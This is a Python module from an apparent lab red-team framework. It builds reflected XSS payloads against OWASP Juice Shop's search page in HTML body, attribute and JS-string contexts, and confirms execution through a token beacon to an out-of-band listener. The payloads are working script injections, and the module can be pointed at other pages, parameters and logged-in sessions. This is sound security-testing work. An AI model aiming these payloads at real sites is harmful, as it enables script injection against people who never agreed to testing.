"""Reflected XSS on Juice Shop search, proven by execution (Y-06; contexts added Y-15).

Juice Shop reflects the `q` search term into the DOM (its documented DOM-based XSS). A
reflected string is NOT a finding on its own: we only keep it if the injected script actually
runs. The payload makes the browser beacon the lab listener with a unique token, and the same
OOB oracle as SSRF checks for the hit. The beacon targets the host-published listener because
the scoped browser re-sends every request from our host, not from inside the lab network.

Three context builders (SRS M02-02): HTML body (`build_search_body`, Y-06's original,
verified live), HTML attribute (`build_search_attribute`) and inline JS string
(`build_search_js_string`). **Honest limitation:** only the body context has a confirmed live
sink on Juice Shop today (its search result binds raw HTML). The attribute and JS-string
builders are real, unit-tested payload builders for a caller that already knows (e.g. from
Y-09's `planner.context` classifier) that a marker reflected into one of those two contexts --
they are not yet proven against a known live sink on a lab target, so `run()` still only
drives the body context by default.

Browser-only, so `run` is an integration/lab path; the builders are pure helpers the unit
tests cover without a browser.

Page/field wiring (2026-12-24, unseen-target follow-up to docs/evidence/red/2026-12-24_unseen-
target-dvwa.md): which page the payload is injected into and which query parameter carries it
are now `path`/`param` parameters on `run()` and on each context builder -- the same
path+field-name pattern `ssrf_oob.py` just gained. Defaults are still Juice Shop's own
`/#/search` and `q`, unchanged. `run()` also gained `cookies`, for a target whose vulnerable
page needs a login first (Juice Shop's own search page never did) -- it only seeds the
browser's cookie jar before the visit, nothing more. The verification standard is untouched:
`OobCallbackOracle` still requires an actual listener hit, from whatever page/param/cookies a
caller points this at.
"""

from urllib.parse import quote

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.lab import JUICE_SHOP, OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

SEARCH_PATH = "/#/search"
# Juice Shop renders the reflected term client-side after the document loads, so the browser
# must dwell on the page for the injected script to run and beacon the listener.
RENDER_WAIT_MS = 3000


def _beacon_js(listener: str, token: str) -> str:
    return f"new Image().src='{listener.rstrip('/')}/xss/{token}'"


def build_search_body(
    base_url: str, listener: str, token: str, *, path: str = SEARCH_PATH, param: str = "q",
) -> tuple[str, str]:
    """HTML body context (Y-06's original, verified live on Juice Shop's search result).

    `<img onerror>` runs a real JS handler when the search sink renders it (proving
    execution, not just HTML injection) and fires reliably headless, unlike an
    `<iframe src="javascript:">`. The Image() beacon avoids any CORS constraint on the
    callback. `path`/`param`, if given, point this at a different page/query field --
    the defaults are Juice Shop's own `/#/search?q=`, unchanged.
    """
    payload = f'<img src=x onerror="{_beacon_js(listener, token)}">'
    return f"{base_url.rstrip('/')}{path}?{param}={quote(payload)}", payload


def build_search_attribute(
    base_url: str, listener: str, token: str, *, path: str = SEARCH_PATH, param: str = "q",
) -> tuple[str, str]:
    """HTML attribute context: the marker lands inside an existing tag's attribute value,
    not between tags. Closes the attribute's own quote first, then adds an `onmouseover`-
    style event attribute that the body builder cannot reach (that one injects a whole new
    tag, this one breaks out of an existing one)."""
    payload = f'" autofocus onfocus="{_beacon_js(listener, token)}" x="'
    return f"{base_url.rstrip('/')}{path}?{param}={quote(payload)}", payload


def build_search_js_string(
    base_url: str, listener: str, token: str, *, path: str = SEARCH_PATH, param: str = "q",
) -> tuple[str, str]:
    """Inline `<script>` string context: the marker lands inside an existing JS string
    literal, so the payload closes that string and the statement, runs its own statement,
    then re-opens a string so the rest of the original script still parses."""
    payload = f"';{_beacon_js(listener, token)};'"
    return f"{base_url.rstrip('/')}{path}?{param}={quote(payload)}", payload


build_search = build_search_body  # Y-06's original name, kept for test_xss_callback.py

CONTEXT_BUILDERS = {
    "html_body": build_search_body,
    "html_attribute": build_search_attribute,
    "js_string": build_search_js_string,
}


def _candidate(url: str, context: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title=f"Reflected XSS in search ({context} context)",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
    context: str = "html_body", path: str = SEARCH_PATH, param: str = "q",
    cookies: list[dict] | None = None,
) -> VerifiedFinding | None:
    """Visit the search page with the chosen context's payload, then check the listener.

    `path`/`param`, if given, replace only which page is visited and which query field
    carries the payload -- the defaults are Juice Shop's own search route, unchanged.
    `cookies`, if given, seeds the browser's own cookie jar (Playwright's own
    `add_cookies()` shape) before the visit -- for a target whose vulnerable page needs a
    login Juice Shop's own search page never did. `OobCallbackOracle` still requires an
    actual listener hit; nothing here weakens that.
    """
    builder = CONTEXT_BUILDERS[context]
    token = token or new_token()
    search_url, payload = builder(base_url, listener, token, path=path, param=param)
    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        if cookies:
            await browser._context.add_cookies(cookies)  # noqa: SLF001 - no public API needed beyond this
        await browser.visit(search_url, wait_ms=RENDER_WAIT_MS)
    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[{"method": "GET", "path": path, "note": f"{param}={payload}"}],
        ).judge()
    return keep(_candidate(search_url, context), verdict, proof)
